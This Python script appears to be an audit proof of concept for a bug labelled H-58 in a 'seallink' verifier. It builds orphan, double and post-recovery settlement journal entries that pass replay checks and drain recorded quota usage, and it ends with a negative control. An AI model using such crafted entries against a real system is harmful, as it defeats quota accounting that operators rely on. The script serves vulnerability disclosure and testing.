#!/usr/bin/env python3
"""PoC for H-58 [Class I — HIGH]:
`FencedJournal.append("settlement")` (`seallink_verifier.py` L1714-1748) guards 1-to-1
reservation <-> settlement reconciliation with `if isinstance(u_res_chk, dict):`, silently
skipping ALL validation whenever `unsettled_reservations.get(invocation_id)` is None AND
never checking `settlement.grant_id == res.grant_id` or `own == row` equality!
Confirmed on `replay_persisted_entries` (`check_continuity() == None`):
  (1) Orphan settlement (`released="10"` for unknown `invocation_id`) drains legitimate `quotas_used` 10 -> 0;
  (2) Double settlement for the same `invocation_id` drains another invocation's `quotas_used` 10 -> 0;
  (3) Post-recovery settlement of a pre-recovery forcibly-burned reservation drains post-recovery `quotas_used` 20 -> 10;
  (4) Negative control: matched unsettled reservation with tampered conservation sum (`released="100"` vs `reserved="10"`)
      is cleanly rejected (`WIRE_MEMBER` / `JOURNAL_LOST` on replay).
"""
from __future__ import annotations

import sys
import seallink_ref as sl
import seallink_verifier as sv

assert sv.jsonschema_available() is True, "Strict Draft 2020-12 jsonschema must be enabled"

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def h32(lbl: str) -> str:
    return sl.sha256(f"poc-h58:{lbl}".encode()).hex()


def replay_entries(jid: str, entries: list[dict], wt: int = 1) -> sv.FencedJournal:
    last_c = entries[-1]["c_after"]
    ew = {"journal_id": jid, "network": "main", "genesis": GENESIS, "pos": len(entries), "commitment": last_c, "active_write_token": wt}
    j = sv.FencedJournal.replay_persisted_entries(
        jid,
        [e["entry"] for e in entries],
        chain_scope=("main", GENESIS),
        write_token=wt,
        external_witness=ew,
        enabled_modules=sv.ALL_OPTIONAL_MODULES,
    )
    return j


def main() -> int:
    gid = h32("gid")
    qkey = ("seallink/count", "mailbox:d/alice:primary", "messages", "term")
    bkey = (f"own:{gid}", qkey, "term")

    def res_line(amt: str) -> dict:
        return {"account": "own", "amount": amt, "bucket_id": "term", "grant_id": gid, "quota_kind": qkey[0], "resource": qkey[1], "unit": qkey[2], "window": qkey[3]}

    def set_line(settled: str, released: str) -> dict:
        return {"account": "own", "bucket_id": "term", "grant_id": gid, "quota_kind": qkey[0], "released": released, "resource": qkey[1], "settled": settled, "unit": qkey[2], "window": qkey[3]}

    def mk_live(lbl: str) -> tuple[sv.FencedJournal, str, list[dict]]:
        jid = h32(lbl)
        ew = {"journal_id": jid, "network": "main", "genesis": GENESIS, "pos": 0, "commitment": None, "active_write_token": 1}
        j = sv.FencedJournal(journal_id=jid, chain_scope=("main", GENESIS), write_token=1, external_witness=ew, enabled_modules=sv.ALL_OPTIONAL_MODULES)
        ew["commitment"] = j.commitment
        return j, jid, []

    # POSITIVE 1: Orphan settlement (unknown invocation_id) drains legitimate quotas_used 10 -> 0!
    j1, jid1, w1 = mk_live("orphan")
    w1.append(j1.append("reservation", {"action": "mail/send", "expires_at": 1770000900, "grant_id": gid, "invocation_id": h32("inv-legit"), "nonce": h32("n1"), "recorded_at": 1770000000, "reservations": [res_line("10")]}))
    w1.append(j1.append("settlement", {"grant_id": gid, "invocation_id": h32("inv-orphan-never-reserved"), "outcome": "refused", "receipt_sha256": h32("r-orph"), "recorded_at": 1770000001, "settlements": [set_line("0", "10")]}))
    jr1 = replay_entries(jid1, w1)
    assert jr1.check_continuity() is None and jr1.quotas_used.get(bkey, 0) == 0, f"Expected drained quota 0, got {jr1.quotas_used.get(bkey)}"
    print(f"PASS [positive 1 — orphan settlement]: replay passes check_continuity()=None and drains quotas_used 10 -> {jr1.quotas_used.get(bkey)}")

    # POSITIVE 2: Double settlement on same invocation_id drains another invocation's quota 10 -> 0!
    j2, jid2, w2 = mk_live("double")
    inv_a, inv_b = h32("inv-a"), h32("inv-b")
    w2.append(j2.append("reservation", {"action": "mail/send", "expires_at": 1770000900, "grant_id": gid, "invocation_id": inv_a, "nonce": h32("na"), "recorded_at": 1770000000, "reservations": [res_line("10")]}))
    w2.append(j2.append("reservation", {"action": "mail/send", "expires_at": 1770000900, "grant_id": gid, "invocation_id": inv_b, "nonce": h32("nb"), "recorded_at": 1770000000, "reservations": [res_line("10")]}))
    w2.append(j2.append("settlement", {"grant_id": gid, "invocation_id": inv_a, "outcome": "refused", "receipt_sha256": h32("ra1"), "recorded_at": 1770000001, "settlements": [set_line("0", "10")]}))
    w2.append(j2.append("settlement", {"grant_id": gid, "invocation_id": inv_a, "outcome": "refused", "receipt_sha256": h32("ra2"), "recorded_at": 1770000002, "settlements": [set_line("0", "10")]}))
    jr2 = replay_entries(jid2, w2)
    assert jr2.check_continuity() is None and jr2.quotas_used.get(bkey, 0) == 0, f"Expected double-settlement drain 20->0, got {jr2.quotas_used.get(bkey)}"
    print(f"PASS [positive 2 — double settlement]: 2nd settlement for inv_a drains inv_b's balance 10 -> {jr2.quotas_used.get(bkey)}")

    # POSITIVE 3: Post-recovery settlement of forcibly-burned pre-recovery reservation drains post-recovery quota 20 -> 10!
    j3, jid3, w3 = mk_live("post-rec")
    inv_pre, inv_post = h32("inv-pre"), h32("inv-post")
    w3.append(j3.append("reservation", {"action": "mail/send", "expires_at": 1770000900, "grant_id": gid, "invocation_id": inv_pre, "nonce": h32("npre"), "recorded_at": 1770000000, "reservations": [res_line("10")]}))
    w3.append(j3.append("recovery", {"boundary_header_time": 1770008000, "boundary_height": 750010, "fenced_at": 1770000100, "new_write_token": 2, "prev_write_token": 1}, check_external_witness=False))
    j3.external_witness["pos"] = j3.pos
    j3.external_witness["commitment"] = j3.commitment
    w3.append(j3.append("reservation", {"action": "mail/send", "expires_at": 1770020000, "grant_id": gid, "invocation_id": inv_post, "nonce": h32("npost"), "recorded_at": 1770009000, "reservations": [res_line("10")]}))
    # inv_pre was forcibly consumed by recovery, so unsettled_reservations.get(inv_pre) is None -> bypasses check!
    w3.append(j3.append("settlement", {"grant_id": gid, "invocation_id": inv_pre, "outcome": "refused", "receipt_sha256": h32("rpre"), "recorded_at": 1770009001, "settlements": [set_line("0", "10")]}))
    jr3 = replay_entries(jid3, w3, wt=1)
    assert jr3.check_continuity() is None and jr3.quotas_used.get(bkey, 0) == 10, f"Expected post-recovery drain 20->10, got {jr3.quotas_used.get(bkey)}"
    print(f"PASS [positive 3 — post-recovery drain]: settling forcibly-burned pre-recovery reservation drains balance 20 -> {jr3.quotas_used.get(bkey)}")

    # NEGATIVE CONTROL: Matched unsettled reservation with tampered conservation sum (released=100 != reserved=10) IS rejected!
    j_neg, _, _ = mk_live("neg")
    inv_m = h32("inv-m")
    j_neg.append("reservation", {"action": "mail/send", "expires_at": 1770000900, "grant_id": gid, "invocation_id": inv_m, "nonce": h32("nm"), "recorded_at": 1770000000, "reservations": [res_line("10")]})
    rejected = False
    try:
        j_neg.append("settlement", {"grant_id": gid, "invocation_id": inv_m, "outcome": "refused", "receipt_sha256": h32("rm"), "recorded_at": 1770000001, "settlements": [set_line("0", "100")]})
    except ValueError as exc:
        assert "WIRE_MEMBER" in str(exc)
        rejected = True
    assert rejected, "Expected WIRE_MEMBER on mismatched sum for unsettled reservation"
    print("PASS [negative control]: matched unsettled reservation with released=100 != reserved=10 properly rejected with WIRE_MEMBER")
    return 0


if __name__ == "__main__":
    sys.exit(main())
